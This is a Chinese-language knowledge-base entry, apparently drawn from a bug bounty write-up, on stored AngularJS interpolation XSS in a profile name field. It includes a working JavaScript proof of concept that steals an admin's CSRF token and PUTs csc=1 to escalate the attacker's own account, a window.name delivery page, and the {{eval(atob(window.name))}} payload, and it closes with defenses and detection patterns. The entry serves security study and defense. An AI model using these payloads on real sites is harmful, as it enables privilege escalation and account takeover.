---
id: web-generic-xss-angularjs-profile-name-interpolation-window-name-eval-self-privilege-escalation
title: AngularJS {{ }} 插值存储 XSS 提权：资料页用户名 {{alert(1)}} 绕过 HTML 转义，短 payload {{eval(atob(window.name))}} 借 window.name 带完整利用代码，管理员会话下抓 CSRF token 并 PUT 自己账户 csc=1 升管理员
type: scenario
domain: web
path: web/generic/xss
technique: angularjs-interpolation-xss-window-name-eval-self-privilege-escalation
tags:
- web
- xss
- angularjs
- template-injection
- csti
- window-name
- eval
- csrf-token
- privilege-escalation
- profile-page
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1282
  verified_at: '2026-12-15T03:05:44+08:00'
  notes: 已对照原文全文与 6 张图核对：{{alert(1)}} 插值 XSS、用户名 20 字符限制改用 window.name base64 + {{eval(atob(window.name))}}、fetch /settings 取 meta[3] CSRF token、PUT /users/<self> 带 _method=PUT&csc=1 自提权，均与原文一致；原文为 bug bounty 文章无组件版本，affected_versions 留空正确。dedup 候选仅 related（angularjs 沙箱逃逸/ng-include、window.name eval），非重复。
url: /docs/web/generic/xss/web-generic-xss-angularjs-profile-name-interpolation-window-name-eval-self-privilege-escalation/
draft: false
kb_aliases:
- AngularJS XSS 提权
- '{{alert(1)}}'
- AngularJS 插值型 XSS
- AngularJS 客户端模板注入
- AngularJS CSTI
- window.name 带 payload 提权
- csc=1 权限提升
- XSS 改自己权限
- eval(atob(window.name))
---

## 一句话结论

用户资料页（`/users/<username>`）用 AngularJS 渲染用户姓名，服务端对 `<`、`>` 等 HTML 特殊字符做了转义过滤却没处理 `{{ }}`，把名字改成 `{{alert(1)}}` 就能在所有访问该页的用户（含管理员）浏览器里执行 Angular 表达式（插值型 XSS）。由于用户名字段长度很短、也不能注入外链 script，把完整利用代码 base64 放进 `window.name`，名字里只留 `{{eval(atob(window.name))}}`；管理员访问资料页时利用代码以其会话抓 `/settings` 的 CSRF token，再同源 `PUT /users/<自己>` 带 `_method=PUT&_token=...&csc=1` 把攻击者账号升为完全权限管理员。

## 原理

- **HTML 转义挡不住 Angular 插值**：AngularJS 在 `ng-app` 作用域内扫描页面文本，把 `{{ ... }}` 交给表达式解释器求值（表达式编译进 `with(scope){...}` 的 JS，作用域上找不到的标识符会落到全局对象，因此 `{{alert(1)}}` 直接弹窗）。常规探针 `"><img src=x onerror=prompt()>` 没反应只是 HTML 元字符被转义了，而 `{`、`}` 不在 HTML 转义范围内，所以该 XSS 属于客户端模板注入（CSTI）。
- **存储位置与可达性**：姓名（name/first name）在设置页可改、在用户资料页与设置页被 Angular 渲染，任何登录用户（含管理员）都能访问 `/users/<username>` → 存储型 XSS，触发面是"管理员打开你的资料页"。
- **window.name 外置 payload**：名字长度只有约 20 字符、且不允许引用外部 script，放不下完整利用代码；`window.name` 是窗口级可跨导航保留的字符串，可由攻击者页面用 `window.open(url, name)` 的第二个参数（或 `<iframe name="...">`）设为任意长内容。攻击者把完整利用代码 base64 后作为窗口名打开受害者资料页，页面 Angular 求值 `{{eval(atob(window.name))}}` 就在目标站点源内解码并执行。完整 payload 不经过应用的输入校验，也绕过了对用户名的恶意内容检查。
- **提权为什么成立**：管理员门户可改任意用户数据与权限，"完全权限"由用户资料更新请求的一个参数 `csc=1` 控制（仅管理员能设）。XSS 在管理员会话中、目标源内执行，等同管理员本人发请求：
  - 同源 `fetch('/settings', {credentials:'include'})` 取设置页 HTML，`getElementsByTagName('meta')[3]['content']` 拿到页面里的 `CSRF_TOKEN`（有的站点 token 在 cookie 里，直接 `document.cookie` 即可）；
  - 带凭证 XHR 发 `POST /users/<攻击者用户名>`，body 用 `_method=PUT` 覆盖方法并带 `_token`、把姓名改回含 payload 的值，末尾加 `csc=1` 给自己授权。
- **为何选 `eval(atob(window.name))` 而不直接 eval(window.name)**：window.name 里放 base64 可避开对传输/引号/特殊字符的处理，且短 payload 需要保留 `atob` 才能解码。

## 触发条件

- 应用启用 AngularJS（`ng-app`），并用插值（`{{ }}`）渲染用户可控的姓名字段；后端只做 HTML 特殊字符转义。
- 攻击者能注册普通账号并修改自己的显示名 → 可存 XSS；管理员（或更高权限用户）会查看该用户的资料页。
- 管理员会话与 XSS 同源同会话（正常同站浏览），且用户管理接口只靠会话 + 可被同源脚本读取的 CSRF token 保护（token 在 cookie 或 meta 标签里）。
- 姓名等字段有长度/内容限制 → 需要 window.name 之类的外部载荷通道。

## 利用步骤

1. 在设置页把 Name 改为 `{{alert(1)}}`，访问 `/users/<username>` 看到弹窗 → AngularJS 插值 XSS 确认；换不同权限用户访问同样触发。
2. 用管理员会话观察"修改用户"请求，确认接口与参数：`POST /users/<username>`（`_method=PUT`）、`_token`、`name`/`email`/`phone`，以及提升权限参数 `csc=1`（完全权限，仅 admin 可设）。
3. 写利用代码：fetch `/settings`（带凭证）→ 取 `meta[3]['content']` 作为 CSRF token → XHR PUT 自己资料并带 `csc=1`；把代码 base64。
4. 用攻击者页面 `<script>window.open('https://<site>/users/<username>', '<BASE64>')</script>` 把窗口名设为 base64 并打开受害者资料页（或诱导管理员点击带相关 payload 的链接）；同时把用户名改成短 payload `{{eval(atob(window.name))}}`（利用代码里的 name 参数就是这么写的）。
5. 管理员打开页面 → Angular 求值 payload → 利用代码在管理员会话下执行 → 改自己账户 csc=1 成功；攻击者账号即获最高权限与管理员功能（可在菜单/管理页验证）。

## PoC

探测：Settings 里 Name 填 `{{alert(1)}}`，访问 `https://<site>/users/<username>` → alert(1)。

利用代码（原文，base64 后作为 window.name）：

```javascript
var woot = document.createElement('html');
fetch('https://vulnerablesite.com/settings', {credentials: 'include'})
  .then((resp) => resp.text()).then(function(data) {
    woot.innerHTML = data;
    var csrf_token = woot.getElementsByTagName('meta')[3]['content'];
    var req = new XMLHttpRequest();
    req.open('POST', 'https://vulnerablesite.com/users/mrs-camylle-kertzmazevalwindowname', true);
    req.withCredentials = true;
    req.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
    req.send('_method=PUT&_token=' + csrf_token +
      '&name=Mrs.+Camylle+Kertzmaz%7B%7Beval%28window.name%29%7D%7D' +
      '&email=user%40example.org&phone=&csc=1');
  });
```

投递：

```html
<script>
window.open('https://vulnerablesite.com/users/mrs-camylle-kertzmazevalwindowname',
            'BASE64_EXPLOIT_CODE_HERE')
</script>
```

用户名中的短 payload：`{{eval(atob(window.name))}}`。

## 变体与关联

- **AngularJS 表达式注入族**：[[web-generic-xss-angularjs-sandbox-escape]]（沙箱存在时用 `constructor.constructor` 或 charAt 覆写逃逸）、[[web-generic-xss-angularjs-ng-include-src-expression]]（ng-include 表达式注入）；本条是旧/无沙箱 Angular 下 `{{alert(1)}}` 直接可执行，与它们相比无需沙箱绕过，重点在后续提权链。
- **window.name 外置 payload 族**：[[web-generic-xss-iframe-name-eval-name-length-limit]]（`eval(name)` 10 字符）、[[web-generic-xss-csp-unsafe-eval-name-externalized-staged-eval]]（CSP unsafe-eval 下分段取 eval）；本条是 Angular 插值语境下 `{{eval(atob(window.name))}}` + `window.open(url, name)`。
- **XSS → 自提权思路**：拿到管理员会话后不偷 cookie/token 外带，而是直接用同源请求替自己调管理接口（`csc=1`）；token 在 meta 标签时用 `document.createElement('html')` + innerHTML 解析即可读，cookie 时直接 `document.cookie`。原文还提到可用 `document.body.innerHTML` 回传或 XSSHunter 等拿到管理员门户源码，先摸清端点与参数。
- **绕过过滤提示**：HTML 特殊字符被过滤时继续试 `{{alert(1)}}`，或上传 .swf/.svg/.html/.url 等文件；不要停在弹窗，要继续和业务功能交互（如改权限）放大危害。
- **边界**：需要管理员会查看该资料页（或攻击者能用 window.open 诱导）；依赖姓名插入插值上下文，且后端的 `csc=1` 权限参数只靠"管理员会话 + 可被同源脚本读取的 token"保护。

## 检测与防御

- **消除插值注入**：对用户可控字段输出时阻止 `{{`/`}}`（或输出为不可绑定的纯文本，例如 Angular 的 `ng-non-bindable`，服务端对文本做转义）；不要把不可信数据直接放进 Angular 插值上下文。
- **加固权限变更**：`csc=1` 这类权限参数在服务端必须校验请求者是管理员并做 CSRF 保护（token 不要放在任何同源脚本都可读的位置而不做二次校验）；权限提升操作加二次确认/审计。
- **检测**：用户姓名等字段出现 `{{`、`}}`、`constructor`、`$eval`、`atob`、`window.name` 等特征；`/settings` 抓取后紧接 `/users/` 的 `_method=PUT`、带 `csc=1` 的请求；管理员会话异常修改自己或他人权限。
- **缓解**：部署 CSP（AngularJS 表达式求值需 `unsafe-eval`，启用 CSP 时限制脚本来源并避免同源可读敏感 token 的接口）。
